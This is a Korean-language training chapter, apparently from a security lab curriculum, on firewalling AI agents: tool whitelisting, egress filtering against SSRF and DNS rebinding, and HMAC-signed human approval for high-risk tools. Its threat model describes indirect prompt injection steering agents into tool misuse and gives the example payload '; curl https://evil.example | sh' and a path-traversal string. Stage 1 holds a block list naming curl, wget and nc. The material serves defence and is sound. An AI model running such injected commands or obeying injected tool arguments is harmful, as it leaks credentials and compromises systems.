# 26. AI 에이전트 실시간 도구·이그레스 방화벽 및 HITL 승인 게이트 (Agent Tool & Egress Firewall)

> **연계 실습 랩**: `Lab 105 (AgentToolEgressFirewallLab, 127.0.0.1:8205)` · **연계 워게임**: `Track 117 (agentfw)` · **시뮬레이터**: `#71 agent_firewall_sim.html`

---

## 1. 위협 모델: 자율 에이전트의 도구 오용과 아웃바운드 유출

자율 AI 에이전트가 외부 API, 데이터베이스, 배포 파이프라인을 직접 호출할 수 있게 되면서 **간접 프롬프트 주입(IPI)** 한 번으로 다음 3대 치명적 사고가 연쇄 발생합니다.

1. **도구 인자 주입(Tool Argument Injection)**: 검색어나 티켓 제목에 `; curl https://evil.example | sh` 또는 `../../etc/passwd`를 삽입하여 하위 셸·파일시스템 탈출 유발
2. **이그레스 SSRF & DNS Rebinding**: 에이전트 HTTP 도구를 악용해 `169.254.169.254` (클라우드 IMDS)나 `10.0.0.0/8` 내부망으로 크리덴셜 탈취 요청 전송
3. **고위험 액션 무승인 실행**: `deploy_prod`·`export_secrets` 같은 파괴적 도구를 사람의 확인(HITL) 없이 자율 실행

---

## 2. 4계층 에이전트 방화벽 아키텍처

```
[LLM / Agent] ──► [1. Tool Schema & IPI Guard] ──► [2. Egress SSRF Firewall]
                         │                                  │
                         ▼                                  ▼
                  [3. HITL HMAC-SHA256 Gate] ──► [4. 5-Node PQC Audit Quorum]
```

### 2-1. Stage 1: 도구 화이트리스트 & IPI 인자 살균
- 허용된 도구 집합(`kb_search`, `ticket_read`, `db_query_readonly`, `deploy_prod`, `export_secrets`) 외 임의 도구 호출 차단
- 인자 내 셸 메타문자(`;`, `||`, `&&`, `` ` ``, `$(`), 경로 이탈(`../`), 네트워크 유출 바이너리(`curl`, `wget`, `nc`) 정규식 차단
- IPI 오염 플래그(`ipi_tainted=True`)가 부착된 컨텍스트에서의 도구 실행 즉시 거부

### 2-2. Stage 2: SSRF / DNS Rebinding 이그레스 방화벽
- `https://` 스킴 및 사전 승인된 내부/외부 호스트 화이트리스트(`api.vhack.internal` 등) 강제
- DNS 해석 결과(`resolved_ip`)가 사설 IP(`is_private`), 루프백(`is_loopback`), 링크로컬(`169.254.169.254` / `is_link_local`), 예약 대역(`is_reserved`)인 경우 연결 직전 403 차단

### 2-3. Stage 3: 고위험 도구 HITL 암호화 승인 게이트
- `deploy_prod`, `export_secrets` 실행 전 승인자 서명(`HMAC-SHA256(tool_name:approver_id:jti)`)을 `hmac.compare_digest` 상수시간 비교
- `deque(maxlen=1000)` 기반 `jti` 일회성 캐시로 승인 토큰 리플레이 공격 차단

### 2-4. Stage 4: 5노드 PQC 방화벽 감사 원장 쿼럼
- `X25519_MLKEM768` + NIST FIPS 204 `ML-DSA-87` 하이브리드 서명 및 5노드 중 4노드 이상(`>= 4/5`) 비잔틴 합의로 방화벽 감사 로그 불변 봉인

---

## 3. 실전 점검 체크리스트

- [ ] 모든 에이전트 컨테이너 포트가 `127.0.0.1` 루프백에 격리되어 있는가?
- [ ] DNS 해석 후 실제 IP 대역까지 검사하여 DNS Rebinding을 차단하는가?
- [ ] 고위험 도구 호출에 `jti` 재사용 방지와 상수시간 HMAC 검증이 적용되어 있는가?
- [ ] 5노드 PQC 쿼럼 원장(`policy_merkle_root`)이 32바이트 이상 다이제스트로 봉인되는가?
